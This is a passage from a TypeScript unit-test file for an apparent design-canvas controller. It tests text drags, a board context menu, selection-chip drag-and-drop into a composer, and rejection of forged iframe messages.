      expect(h.state().tool).toBe("hand");
      keydown(h, "KeyV");
      // The next drag is the canvas's again, pressed inside the area.
      h.cursor.at = { x: 400, y: 300 };
      await dragging(h, { rects: [RECT, { ...RECT, y: 40 }] });
      expect(painted(h)).toHaveLength(2);
    } finally { h.controller.dispose(); }
  });

  it("the app losing focus before the canvas reported its Select press still tells the canvas to end whatever it holds", () => {
    const h = harness();
    try {
      h.doc.hasFocus = () => false;
      h.host.dispatchEvent(new Event("blur"));
      expect(ofType(h, "text-release")).toEqual([{ type: "text-release", epoch: 0 }]);
    } finally { h.controller.dispose(); }
  });

  it("an end the app sends names the press it was for, and only that press's late ranges are dropped", async () => {
    for (const end of ["blur", "buttons"] as const) {
      const h = harness();
      try {
        await selectDrag(h, { x: 400, y: 300 }, { press: 3 });
        if (end === "blur") { h.doc.hasFocus = () => false; h.host.dispatchEvent(new Event("blur")); h.doc.hasFocus = () => true; }
        else h.host.dispatchEvent(Object.assign(new Event("pointermove"), { buttons: 0 }));
        expect([end, ofType(h, "text-release")]).toEqual([end, [{ type: "text-release", epoch: 0, press: 3 }]]);
        await dragging(h, { press: 3, rects: [RECT, { ...RECT, y: 40 }] });
        expect(painted(h)).toHaveLength(1);
        // The next press, before the canvas's report for the one that ended.
        await dragging(h, { press: 4, rects: [RECT, { ...RECT, y: 40 }] });
        expect(painted(h)).toHaveLength(2);
      } finally { h.controller.dispose(); }
    }
  });

  it("a new press after the app ended a drag goes through its own cursor check; the ended press's final report is still taken", async () => {
    const blur = (h: H) => { h.doc.hasFocus = () => false; h.host.dispatchEvent(new Event("blur")); h.doc.hasFocus = () => true; };
    const h = harness();
    try {
      await selectDrag(h, { x: 400, y: 300 }, { press: 3 });
      blur(h);
      // The cursor is outside the area now, so only a range already believed may paint.
      h.cursor.at = { x: 900, y: 300 };
      const asked = h.pointer.mock.calls.length;
      await dragging(h, { press: 4, rects: [RECT, { ...RECT, y: 40 }] });
      expect(h.pointer.mock.calls.length).toBe(asked + 1);
      expect(painted(h)).toEqual([]);
      expect(ofType(h, "clear-text")).toHaveLength(1);
      await h.frames(3);
      expect(ofType(h, "text-edge")).toEqual([]);
    } finally { h.controller.dispose(); }
    const g = harness();
    try {
      await selectDrag(g, { x: 400, y: 300 }, { press: 3 });
      blur(g);
      g.cursor.at = { x: 900, y: 300 };
      await range(g, { press: 3 });
      expect(painted(g)).toHaveLength(1);
      expect(copied(g)).toBe("Copy me");
    } finally { g.controller.dispose(); }
  });

  describe("does not run outside a text drag, with the button held at an edge", () => {
    it.each([
      ["a Select press the canvas reports no range for (off text, or under 4 px)", async (h: H) => { h.cursor.at = { x: 900, y: 300 }; }],
      ["a Hand pan", async (h: H) => {
        h.controller.setTool("hand");
        layerPointer(h, "pointerdown", { clientX: 100, clientY: 100 });
        h.receive({ type: "text-hit", document: "doc", probe: ofType(h, "text-press").at(-1)?.probe, hit: false });
        layerPointer(h, "pointermove", { clientX: -100, clientY: 300 });
      }],
      ["a Hand press still waiting for the canvas's answer", async (h: H) => {
        h.controller.setTool("hand");
        layerPointer(h, "pointerdown", { clientX: 100, clientY: 100 });
        layerPointer(h, "pointermove", { clientX: -100, clientY: 300 });
      }],
      ["a Space drag", async (h: H) => {
        keydown(h, "Space");
        layerPointer(h, "pointerdown", { clientX: 100, clientY: 100 });
        layerPointer(h, "pointermove", { clientX: -100, clientY: 300 });
      }],
      ["Capture area, even with a range the canvas posts", async (h: H) => {
        h.controller.startCapture();
        h.cursor.at = { x: 900, y: 300 };
        await dragging(h);
      }],
    ])("%s", async (_name, act) => {
      const h = harness();
      try {
        await act(h);
        const asked = h.pointer.mock.calls.length;
        const before = view(h);
        await h.frames(4);
        expect(view(h)).toEqual(before);
        expect(ofType(h, "text-edge")).toEqual([]);
        expect(h.pointer.mock.calls.length).toBe(asked);
      } finally { h.controller.dispose(); }
    });
  });
});

// The board menu: the controller decides when it opens and where; App renders it (BoardContextMenu).
describe("board menu", () => {
  afterEach(() => { endCanvasDrag(); vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  const flush = async () => { for (let i = 0; i < 4; i++) await Promise.resolve(); };
  // The canvas names its document in each layout and in each context request.
  const harness = () => {
    const h = selectionHarness();
    h.layout({ document: "d1" });
    const menu = { open: vi.fn(), close: vi.fn() };
    h.controller.boardMenu = menu;
    return { ...h, menu };
  };
  const context = (h: H, seq: number, document = "d1") => h.receive({ type: "context", seq, document });
  const fire = (target: EventTarget, type: string, init: Record<string, unknown> = {}) => {
    const event = Object.assign(new Event(type, { cancelable: true, bubbles: true }), { button: 0, buttons: 0, clientX: 0, clientY: 0, metaKey: false, shiftKey: false, altKey: false, ctrlKey: false, ...init });
    target.dispatchEvent(event);
    return event;
  };
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);

  describe("from a canvas right-click", () => {
    it("opens at main's cursor point once the selection the right-click made applies", async () => {
      const h = harness();
      try {
        h.select(1);
        context(h, 1);
        await flush();
        expect(h.menu.open).toHaveBeenCalledExactlyOnceWith({ x: 400, y: 300 });
      } finally { h.controller.dispose(); }
    });

    it("a forged request opens nothing while main puts the cursor outside the canvas area, cannot read it, or answers late", async () => {
      vi.useFakeTimers();
      const h = harness();
      try {
        h.select(1);
        for (const at of [{ x: 900, y: 300 }, { x: 400, y: -1 }, { x: 800, y: 300 }, null]) {
          h.cursor.at = at;
          context(h, 1);
          await flush();
        }
        h.cursor.at = { x: 400, y: 300 };
        let answer: (point: { x: number; y: number }) => void = () => {};
        h.pointer.mockImplementationOnce(() => new Promise(resolve => { answer = resolve; }));
        context(h, 1);
        vi.advanceTimersByTime(501);
        answer({ x: 400, y: 300 });
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    it("opens nothing for a request at an older seq or without a selection", async () => {
      const h = harness();
      try {
        h.select(2);
        context(h, 1);
        h.receive({ type: "clear", seq: 3 });
        context(h, 3);
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
        // A command the renderer sent after the right-click's selection makes the request stale, even once main answers.
        h.select(4);
        context(h, 4);
        h.controller.selectFrame(0, "intro");
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    it("opens nothing for a request racing a command not answered yet, nor for one from a document since replaced at the same address", async () => {
      const h = harness();
      try {
        h.select(1);
        h.controller.selectFrame(0, "intro");
        context(h, 1);
        context(h, 2);
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
        h.select(2, { target: { rect: { x: 0, y: 0, width: 10, height: 10 }, tag: "section", frame: { id: "intro" }, frameIndex: 0, path: [] } });
        // The canvas replaced its own document at the same address: seqs start again and the selection is found again.
        h.layout({ document: "d2" });
        const reanchor = posted(h).filter(message => message.type === "select-anchor").at(-1)!;
        h.select(reanchor.seq as number, { answer: "select-anchor" });
        context(h, reanchor.seq as number, "d1");
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
        context(h, reanchor.seq as number, "d2");
        await flush();
        expect(h.menu.open).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it("gives up when focus moves elsewhere while main reads the cursor, but not for the right-click's own move to the canvas area", async () => {
      const h = harness();
      try {
        h.select(1);
        await flush();
        const held = () => { let answer!: (point: { x: number; y: number }) => void; h.pointer.mockImplementationOnce(() => new Promise(resolve => { answer = resolve; })); return (point: { x: number; y: number }) => answer(point); };
        let answer = held();
        context(h, 1);
        h.doc.activeElement = { name: "composer" };
        answer({ x: 400, y: 300 });
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
        answer = held();
        context(h, 1);
        h.doc.activeElement = h.viewport;
        answer({ x: 400, y: 300 });
        await flush();
        expect(h.menu.open).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it.each<[string, (h: H) => void]>([
      ["a pick", h => { h.controller.pick(); }],
      ["Capture area", h => { h.controller.startCapture(); }],
      ["a reload finding the selection again", h => { h.controller.command("reload"); }],
      ["a modal or a page over the canvas", h => { h.controller.setCanvasPage(false); }],
    ])("opens nothing during %s", async (_name, act) => {
      const h = harness();
      try {
        h.select(1);
        act(h);
        context(h, 1);
        await flush();
        expect(h.menu.open).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });
  });

  describe("closes", () => {
    it("when a reload loses the selection or another canvas opens, and only while it is open", async () => {
      const h = harness();
      try {
        h.select(1);
        h.receive({ type: "clear", seq: 2 });
        expect(h.menu.close).not.toHaveBeenCalled();
        h.select(3);
        context(h, 3);
        await flush();
        expect(h.menu.open).toHaveBeenCalledOnce();
        h.controller.command("reload");
        h.layout({ document: "d2" });
        expect(h.menu.close).not.toHaveBeenCalled();
        h.select(1, { target: null, answer: "select-anchor" });
        expect(h.state().notice).toBe(SELECTION_LOST);
        expect(h.menu.close).toHaveBeenCalledOnce();
        h.select(2);
        context(h, 2, "d2");
        await flush();
        h.controller.openCanvas("/repo", h.other);
        expect(h.menu.close).toHaveBeenCalledTimes(2);
      } finally { h.controller.dispose(); }
    });

    it("not again once App says it closed", async () => {
      const h = harness();
      try {
        h.select(1);
        context(h, 1);
        await flush();
        h.controller.boardMenuClosed();
        h.receive({ type: "clear", seq: 2 });
        expect(h.menu.close).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });
  });

  describe("from a frame label", () => {
    const FRAMES = [{ id: "plans", title: "Plans", prototype: "390x844", x: 0, y: 100, width: 200, height: 120 }, { id: "notes", x: 250, y: 100, width: 200, height: 120 }];
    const labelled = () => { const h = harness(); h.layout({ document: "d1", frames: FRAMES }); return h; };
    const hit = (h: H, at: number) => h.marks.find(mark => mark.className === "frame-labels")!.children[at]! as unknown as EventTarget;
    const picks = (h: H) => posted(h).filter(message => message.type === "pick-frame");
    const frameAnswer = (h: H, index: number) => { const pick = picks(h).at(-1)!; h.receive({ type: "select", seq: pick.seq, targets: [{ rect: { x: 0, y: 100, width: 200, height: 120 }, tag: "section", frame: { id: FRAMES[index]!.id }, frameIndex: index, path: [] }] }); };

    it("a right-click or Ctrl-click selects the frame, then opens its menu at the pointer without asking main", async () => {
      const h = labelled();
      try {
        // The event is the app document's own, so main's cursor reading plays no part.
        h.cursor.at = null;
        const event = fire(hit(h, 1), "contextmenu", { button: 2, clientX: 300, clientY: 170 });
        expect(event.defaultPrevented).toBe(true);
        expect(picks(h)).toEqual([expect.objectContaining({ index: 1, id: "notes" })]);
        expect(h.menu.open).not.toHaveBeenCalled();
        frameAnswer(h, 1);
        expect(h.menu.open).toHaveBeenCalledExactlyOnceWith({ x: 300, y: 170 });
        h.controller.boardMenuClosed();
        // Already selected: it opens at once. Ctrl-click arrives as the same event, with the primary button.
        fire(hit(h, 1), "contextmenu", { button: 0, ctrlKey: true, clientX: 310, clientY: 172 });
        expect(picks(h)).toHaveLength(1);
        expect(h.menu.open).toHaveBeenLastCalledWith({ x: 310, y: 172 });
      } finally { h.controller.dispose(); }
    });

    it("an already selected label still closes the open lists first, so the menu opens over a closed popover", () => {
      const h = labelled();
      try {
        fire(hit(h, 1), "contextmenu", { button: 2, clientX: 300, clientY: 170 });
        frameAnswer(h, 1);
        h.controller.boardMenuClosed();
        let popover = true;
        h.controller.overlayOpen = () => popover;
        h.controller.canvasPress(() => { popover = false; });
        fire(hit(h, 1), "contextmenu", { button: 2, clientX: 310, clientY: 172 });
        expect(h.menu.open).toHaveBeenLastCalledWith({ x: 310, y: 172 });
        expect(h.menu.open).toHaveBeenCalledTimes(2);
      } finally { h.controller.dispose(); }
    });

    it("opens only for the reply that selects that label's frame in that document", () => {
      const h = labelled();
      try {
        fire(hit(h, 1), "contextmenu", { button: 2, clientX: 300, clientY: 170 });
        const pick = picks(h).at(-1)!;
        // A click's selection can take the same seq as the command before its reply arrives.
        h.select(pick.seq as number);
        frameAnswer(h, 1);
        expect(h.menu.open).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    it.each<[string, (h: H) => void]>([
      ["a press elsewhere in the app", h => { h.host.dispatchEvent(Object.assign(new Event("pointerdown"), { button: 0 })); }],
      ["a key", h => { h.host.dispatchEvent(Object.assign(new Event("keydown"), { key: "a", code: "KeyA" })); }],
      ["focus moving", h => { h.host.dispatchEvent(new Event("focus")); }],
      ["a second passing", () => { vi.advanceTimersByTime(1001); }],
    ])("a late reply after %s opens nothing and takes no focus", (_name, act) => {
      vi.useFakeTimers();
      const h = labelled();
      try {
        fire(hit(h, 1), "contextmenu", { button: 2, clientX: 300, clientY: 170 });
        act(h);
        frameAnswer(h, 1);
        expect(h.state().selection?.frame?.id).toBe("notes");
        expect(h.menu.open).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    // The label's frame left the canvas before the command arrived: the canvas ends the command with the selection kept.
    it("a frame gone before its command arrives opens no menu for it, and the kept selection's next right-click opens", async () => {
      const h = labelled();
      try {
        h.select(1);
        await flush();
        fire(hit(h, 1), "contextmenu", { button: 2, clientX: 300, clientY: 170 });
        const pick = picks(h).at(-1)!;
        h.select(pick.seq as number, { answer: "kept" });
        expect(h.menu.open).not.toHaveBeenCalled();
        expect(h.state().selection?.element?.doanId).toBe("cta");
        context(h, pick.seq as number);
        await flush();
        expect(h.menu.open).toHaveBeenCalledExactlyOnceWith({ x: 400, y: 300 });
      } finally { h.controller.dispose(); }
    });

    it("changes nothing while a reload finds the selection again", () => {
      const h = labelled();
      try {
        h.select(1);
        h.controller.command("reload");
        h.layout({ document: "d2", frames: FRAMES });
        fire(hit(h, 1), "contextmenu", { button: 2, clientX: 300, clientY: 170 });
        expect(picks(h)).toEqual([]);
        expect(h.menu.open).not.toHaveBeenCalled();
        expect(h.state().selection?.element?.doanId).toBe("cta");
      } finally { h.controller.dispose(); }
    });

    it("opens nothing during a pick or a label drag; a left click on the label still selects", async () => {
      const h = labelled();
      try {
        h.controller.pick();
        fire(hit(h, 0), "contextmenu", { button: 2 });
        h.controller.cancelPick();
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        fire(hit(h, 0), "dragstart", { clientX: 10, clientY: 10, dataTransfer: { setData: vi.fn(), setDragImage: vi.fn(), types: [] } });
        fire(hit(h, 0), "contextmenu", { button: 2, buttons: 3 });
        expect(picks(h)).toEqual([]);
        expect(h.menu.open).not.toHaveBeenCalled();
        endCanvasDrag();
        fire(hit(h, 0), "dragend");
        fire(hit(h, 0), "pointerdown", { clientX: 10, clientY: 10 });
        fire(hit(h, 0), "click", { clientX: 10, clientY: 10 });
        expect(picks(h)).toEqual([expect.objectContaining({ index: 0, id: "plans" })]);
      } finally { h.controller.dispose(); }
    });
  });

  describe("from the keyboard", () => {
    // The selected rect's screen box: the board's view puts board (x, y) at view.x + x * scale.
    const screenBox = (h: H) => { const v = h.controller.currentView(); return { left: v.x + 10 * v.scale, bottom: v.y + 38 * v.scale }; };

    it("a contextmenu event on the focused canvas area opens the selection's menu below it; with nothing selected, nothing", () => {
      const h = harness();
      try {
        h.select(1);
        // Not focused: a contextmenu event that is no right-click's opens nothing.
        expect(fire(h.viewport, "contextmenu").defaultPrevented).toBe(false);
        expect(h.menu.open).not.toHaveBeenCalled();
        h.doc.activeElement = h.viewport;
        const event = fire(h.viewport, "contextmenu");
        expect(event.defaultPrevented).toBe(true);
        const box = screenBox(h);
        expect(h.menu.open).toHaveBeenCalledExactlyOnceWith({ x: box.left, y: box.bottom + 4 });
        h.controller.boardMenuClosed();
        h.receive({ type: "clear", seq: 2 });
        expect(fire(h.viewport, "contextmenu").defaultPrevented).toBe(false);
        expect(h.menu.open).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it("Shift+F10 with focus on the canvas area does the same, and nothing with focus elsewhere", () => {
      const h = harness();
      try {
        h.select(1);
        h.doc.activeElement = {};
        h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { key: "F10", code: "F10", shiftKey: true }));
        expect(h.menu.open).not.toHaveBeenCalled();
        h.doc.activeElement = h.viewport;
        const key = Object.assign(new Event("keydown", { cancelable: true }), { key: "F10", code: "F10", shiftKey: true });
        h.host.dispatchEvent(key);
        expect(key.defaultPrevented).toBe(true);
        expect(h.menu.open).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it("opens at the area's edge for a selection that reaches past its bottom or right", () => {
      const h = harness();
      try {
        h.doc.activeElement = h.viewport;
        const shiftF10 = () => h.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { key: "F10", code: "F10", shiftKey: true }));
        const v = h.controller.currentView();
        h.select(1, { target: { ...h.target, rect: { x: 10, y: 5000, width: 60, height: 18 } } });
        shiftF10();
        expect(h.menu.open).toHaveBeenLastCalledWith({ x: v.x + 10 * v.scale, y: 600 });
        h.controller.boardMenuClosed();
        h.select(2, { target: { ...h.target, rect: { x: 5000, y: 20, width: 60, height: 18 } } });
        shiftF10();
        expect(h.menu.open).toHaveBeenLastCalledWith({ x: 800, y: v.y + 38 * v.scale + 4 });
        expect(h.menu.open).toHaveBeenCalledTimes(2);
      } finally { h.controller.dispose(); }
    });

    it("a right-click on the board margin clears the selection as a click there does and opens nothing", () => {
      const h = harness();
      try {
        h.select(1);
        h.doc.activeElement = h.viewport;
        // The window hears the press first; a right press elsewhere in the app leaves the area's next event the keyboard's.
        const press = (target: unknown) => { const event = Object.assign(new Event("pointerdown"), { button: 2, ctrlKey: false }); Object.defineProperty(event, "target", { value: target }); h.host.dispatchEvent(event); };
        press({});
        fire(h.viewport, "contextmenu");
        expect(h.menu.open).toHaveBeenCalledOnce();
        h.controller.boardMenuClosed();
        press(h.viewport);
        fire(h.viewport, "contextmenu", { button: 2 });
        expect(h.state().selection).toBeNull();
        expect(h.menu.open).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });
  });
});

describe("selection element pointer drag", () => {
  afterEach(() => { cancelPointerChipDrag(); endCanvasDrag(); vi.unstubAllGlobals(); });

  const flush = () => new Promise<void>(resolve => setTimeout(resolve, 0));

  function dragSetup(over: { reason?: string | null } = {}) {
    const h = selectionHarness();
    // Attach a fake body so CanvasController can mount and remove .chip-drag-ghost.
    const bodyChildren: unknown[] = [];
    const body = { append: vi.fn((node: unknown) => { bodyChildren.push(node); }) };
    Object.assign(h.doc, { body });
    const composerRootRect = { left: 900, top: 400, right: 1200, bottom: 560, x: 900, y: 400, width: 300, height: 160 };
    const composerFieldRect = { left: 920, top: 420, right: 1180, bottom: 480, x: 920, y: 420, width: 260, height: 60 };
    const fieldEl = {
      getBoundingClientRect: () => composerFieldRect,
      contains: (node: unknown) => node === fieldEl,
    } as unknown as HTMLElement;
    const rootEl = {
      getBoundingClientRect: () => composerRootRect,
      closest: () => null,
      contains: (node: unknown) => node === rootEl || node === fieldEl,
    } as unknown as HTMLElement;
    const hit = { node: fieldEl as unknown };
    h.doc.elementFromPoint = () => hit.node;
    const showPointerDrop = vi.fn();
    const dropPointerChip = vi.fn(() => "inserted" as const);
    const setPointerRefusal = vi.fn();
    const composer: ChipComposer = {
      root: "/repo",
      canvas: h.row.path,
      canTake: () => over.reason ?? null,
      canTakeMany: () => over.reason ?? null,
      insert: vi.fn(() => "inserted" as const),
      dropPointerChips: vi.fn(() => "inserted" as const),
      focus: vi.fn(),
      element: () => rootEl,
      fieldElement: () => fieldEl,
      showPointerDrop,
      dropPointerChip,
      setPointerRefusal,
    };
    const unregister = registerChipComposer("canvas", composer);
    h.layout({ document: "doc-1" });
    h.select(1);
    const posted = () => h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>);
    const toBoard = (appX: number, appY: number) => screenToBoard(h.controller.currentView(), { x: appX, y: appY });
    return { ...h, body, bodyChildren, rootEl, fieldEl, hit, composer, showPointerDrop, dropPointerChip, setPointerRefusal, unregister, posted, toBoard };
  }

  it("verifies pointer:get at start and drop, mounts ghost, keeps canvasDragging() false, and drops chip at composer text", async () => {
    const s = dragSetup();
    try {
      // OS cursor is inside .area (0..800 x 0..600) at drag start.
      s.cursor.at = { x: 200, y: 200 };
      const startPt = s.toBoard(200, 200);
      s.receive({ type: "selection-drag-start", document: "doc-1", x: startPt.x, y: startPt.y });
      await flush();

      expect(pointerChipDragging()).toBe(true);
      // .board-shield uses canvasDragging(), which must remain false so iframe keeps pointer capture.
      expect(canvasDragging()).toBe(false);
      expect(s.body.append).toHaveBeenCalledOnce();
      const ghost = s.bodyChildren[0] as { className: string; remove: ReturnType<typeof vi.fn>; getAttribute: (k: string) => string | null };
      expect(ghost.className).toBe("chip-drag-ghost");
      expect(ghost.getAttribute("aria-hidden")).toBe("true");
      expect(s.doc.documentElement.hasAttribute("data-selection-drag-cursor")).toBe(true);

      // Move over composer text -> cursor switches to copy and caret updates.
      const textPt = s.toBoard(950, 440);
      s.receive({ type: "selection-drag-move", document: "doc-1", x: textPt.x, y: textPt.y });
      expect(s.showPointerDrop).toHaveBeenLastCalledWith({ x: expect.closeTo(950, 4), y: expect.closeTo(440, 4) });
      expect(s.posted().filter(m => m.type === "selection-drag-cursor").at(-1)).toEqual({ type: "selection-drag-cursor", document: "doc-1", cursor: "copy" });

      // Drop with OS cursor verified over composer -> inserts element anchor and cleans up ghost/cursor.
      s.cursor.at = { x: 950, y: 440 };
      s.receive({ type: "selection-drag-end", document: "doc-1", x: textPt.x, y: textPt.y });
      await flush();

      expect(s.dropPointerChip).toHaveBeenCalledWith(targetAnchor(s.target), { x: expect.closeTo(950, 4), y: expect.closeTo(440, 4) });
      expect(pointerChipDragging()).toBe(false);
      expect(ghost.remove).toHaveBeenCalled();
      expect(s.doc.documentElement.hasAttribute("data-selection-drag-cursor")).toBe(false);
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });

  it("blocks forged selection-drag-start when OS cursor is outside .area or document token mismatches", async () => {
    const s = dragSetup();
    try {
      // Wrong document token
      s.cursor.at = { x: 200, y: 200 };
      s.receive({ type: "selection-drag-start", document: "wrong-doc", x: 10, y: 10 });
      await flush();
      expect(pointerChipDragging()).toBe(false);

      // OS cursor outside .area (e.g. already resting over composer) -> blocked and iframe cancelled
      s.cursor.at = { x: 950, y: 440 };
      s.receive({ type: "selection-drag-start", document: "doc-1", x: 10, y: 10 });
      await flush();
      expect(pointerChipDragging()).toBe(false);
      expect(s.posted().at(-1)).toEqual({ type: "selection-drag-cancel", document: "doc-1" });
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });

  it("blocks forged selection-drag-end drop when OS cursor is outside composer even if coordinates spoof composer", async () => {
    const s = dragSetup();
    try {
      s.cursor.at = { x: 200, y: 200 };
      const startPt = s.toBoard(200, 200);
      s.receive({ type: "selection-drag-start", document: "doc-1", x: startPt.x, y: startPt.y });
      await flush();
      expect(pointerChipDragging()).toBe(true);

      // Forged drop coordinates inside composer, but real OS cursor is still over the board!
      const spoofed = s.toBoard(950, 440);
      s.cursor.at = { x: 250, y: 250 };
      s.receive({ type: "selection-drag-end", document: "doc-1", x: spoofed.x, y: spoofed.y });
      await flush();

      expect(s.dropPointerChip).not.toHaveBeenCalled();
      expect(pointerChipDragging()).toBe(false);
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });

  it("suppresses shortcuts, Following, and refindHover during drag, and Esc cancels only the drag keeping selection", async () => {
    const s = dragSetup();
    try {
      s.cursor.at = { x: 200, y: 200 };
      const startPt = s.toBoard(200, 200);
      s.receive({ type: "selection-drag-start", document: "doc-1", x: startPt.x, y: startPt.y });
      await flush();
      expect(pointerChipDragging()).toBe(true);

      // Tool shortcuts V/H/Space/Shift2/ShiftSpace are blocked during drag
      const keyH = Object.assign(new Event("keydown", { cancelable: true }), { key: "h", code: "KeyH" });
      s.host.dispatchEvent(keyH);
      expect(keyH.defaultPrevented).toBe(true);
      expect(s.state().tool).toBe("select");

      const keySpace = Object.assign(new Event("keydown", { cancelable: true }), { key: " ", code: "Space" });
      s.host.dispatchEvent(keySpace);
      expect(keySpace.defaultPrevented).toBe(true);
      expect(s.layer.hidden).toBe(true);

      // Esc consumes only the drag and keeps selection intact (no select-parent posted)
      const beforeSelectParent = s.posted().filter(m => m.type === "select-parent").length;
      const esc = Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape", code: "Escape" });
      s.host.dispatchEvent(esc);
      expect(esc.defaultPrevented).toBe(true);
      expect(pointerChipDragging()).toBe(false);
      expect(s.state().selection).not.toBeNull();
      expect(s.posted().filter(m => m.type === "select-parent")).toHaveLength(beforeSelectParent);
      expect(s.posted().at(-1)).toEqual({ type: "selection-drag-cancel", document: "doc-1" });
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });

  it("cancels and cleans up on same-URL reload, app blur, pointerOnApp buttons===0, and conversation switch", async () => {
    const s = dragSetup();
    try {
      const startDrag = async (doc: string) => {
        s.cursor.at = { x: 200, y: 200 };
        const p = s.toBoard(200, 200);
        s.receive({ type: "selection-drag-start", document: doc, x: p.x, y: p.y });
        await flush();
        expect(pointerChipDragging()).toBe(true);
      };

      // 1. Same-URL reload (new document token)
      await startDrag("doc-1");
      s.layout({ document: "doc-2" });
      expect(pointerChipDragging()).toBe(false);
      expect(s.doc.documentElement.hasAttribute("data-selection-drag-cursor")).toBe(false);

      // Re-select after reload
      s.select(2);

      // 2. pointerOnApp with (buttons & 1) === 0 fallback
      await startDrag("doc-2");
      s.host.dispatchEvent(Object.assign(new Event("pointermove"), { buttons: 0, altKey: false, metaKey: false }));
      expect(pointerChipDragging()).toBe(false);
      expect(s.posted().at(-1)).toEqual({ type: "selection-drag-cancel", document: "doc-2" });

      // 3. app blur (Cmd+Tab)
      await startDrag("doc-2");
      const cancelsBefore = s.posted().filter(m => m.type === "selection-drag-cancel").length;
      s.doc.hasFocus = () => false;
      s.host.dispatchEvent(new Event("blur"));
      s.doc.hasFocus = () => true;
      expect(pointerChipDragging()).toBe(false);
      expect(s.posted().filter(m => m.type === "selection-drag-cancel")).toHaveLength(cancelsBefore + 1);
      expect(s.posted().filter(m => m.type === "selection-drag-cancel").at(-1)).toEqual({ type: "selection-drag-cancel", document: "doc-2" });

      // 4. External cancel (conversation switch / composer unmount)
      await startDrag("doc-2");
      cancelPointerChipDrag();
      expect(pointerChipDragging()).toBe(false);
      expect(s.posted().at(-1)).toEqual({ type: "selection-drag-cancel", document: "doc-2" });
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });

  it("does not let pointerOnApp(buttons===0) cancel a fast drop waiting on start pointer:get", async () => {
    const s = dragSetup();
    try {
      const pendingReads: ((point: { x: number; y: number } | null) => void)[] = [];
      s.pointer.mockImplementation(() => new Promise<{ x: number; y: number } | null>(resolve => { pendingReads.push(resolve); }));
      const startPt = s.toBoard(200, 200);
      const dropPt = s.toBoard(950, 440);
      s.receive({ type: "selection-drag-start", document: "doc-1", x: startPt.x, y: startPt.y });
      s.receive({ type: "selection-drag-end", document: "doc-1", x: dropPt.x, y: dropPt.y });
      // App hears a pointermove with buttons === 0 after iframe released capture, before start pointer:get answers.
      s.host.dispatchEvent(Object.assign(new Event("pointermove"), { buttons: 0, altKey: false, metaKey: false }));
      // Resolve start pointer:get (inside .area), then drop pointer:get (inside composer).
      pendingReads.shift()!({ x: 200, y: 200 });
      await flush();
      expect(pendingReads.length).toBeGreaterThan(0);
      pendingReads.shift()!({ x: 950, y: 440 });
      await flush();
      expect(s.dropPointerChip).toHaveBeenCalledWith(targetAnchor(s.target), { x: expect.closeTo(950, 4), y: expect.closeTo(440, 4) });
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });

  it("recovers board hover via refindHover when Esc cancels an active selection drag", async () => {
    const s = dragSetup();
    try {
      s.cursor.at = { x: 200, y: 200 };
      const startPt = s.toBoard(200, 200);
      s.receive({ type: "selection-drag-start", document: "doc-1", x: startPt.x, y: startPt.y });
      await flush();
      expect(pointerChipDragging()).toBe(true);

      // Resting pointer is over the canvas iframe when Esc cancels the drag.
      s.doc.elementFromPoint = () => s.current();
      const hoverAtBefore = s.posted().filter(m => m.type === "hover-at").length;
      s.host.dispatchEvent(Object.assign(new Event("keydown", { cancelable: true }), { key: "Escape", code: "Escape" }));
      await flush();
      expect(s.posted().filter(m => m.type === "hover-at")).toHaveLength(hoverAtBefore + 1);
    } finally {
      s.unregister();
      s.controller.dispose();
    }
  });
});

it("settles a deferred control destination once on replacement, departure or target loss", () => {
  const { controller, row } = loadedController();
  try {
    const repo: FolderEntry = { path: "/repo", kind: "list", servedRev: 0, canvases: [row] };
    for (const cancel of [() => controller.cancelWorkspaceOpen(), () => controller.showOverview(), () => controller.updateEntries([repo])]) {
      controller.updateEntries([repo, { path: "/added", kind: "loading" }]);
      const entered = vi.fn(), unavailable = vi.fn();
      controller.openWorkspace("/added", entered, false, unavailable, true, unavailable);
      cancel();
      controller.updateEntries([repo, { path: "/added", kind: "list", servedRev: 0, canvases: [] }]);
      expect(entered).not.toHaveBeenCalled(); expect(unavailable).toHaveBeenCalledTimes(1);
    }
  } finally { controller.dispose(); }
});

describe("find in canvas", () => {
  afterEach(() => { vi.useRealTimers(); vi.unstubAllGlobals(); });
  type H = ReturnType<typeof selectionHarness>;
  // The viewport is 800 × 600; the find bar's caller passes the area left for matches.
  const SAFE = { x: 32, y: 80, width: 736, height: 440 };
  const harness = () => { const h = selectionHarness(); h.layout({ document: "doc" }); return h; };
  const posted = (h: H) => h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>);
  const finds = (h: H) => posted(h).filter(message => message.type === "find");
  const match = (y: number, over: Record<string, unknown> = {}) => ({ rects: [{ x: 10, y, width: 40, height: 12 }], anchor: { selector: '[data-doan-id="cta"]', doanId: "cta" }, frame: "hero", ...over });
  const answer = (h: H, matches: unknown[], over: Record<string, unknown> = {}) => {
    const asked = finds(h).at(-1)!;
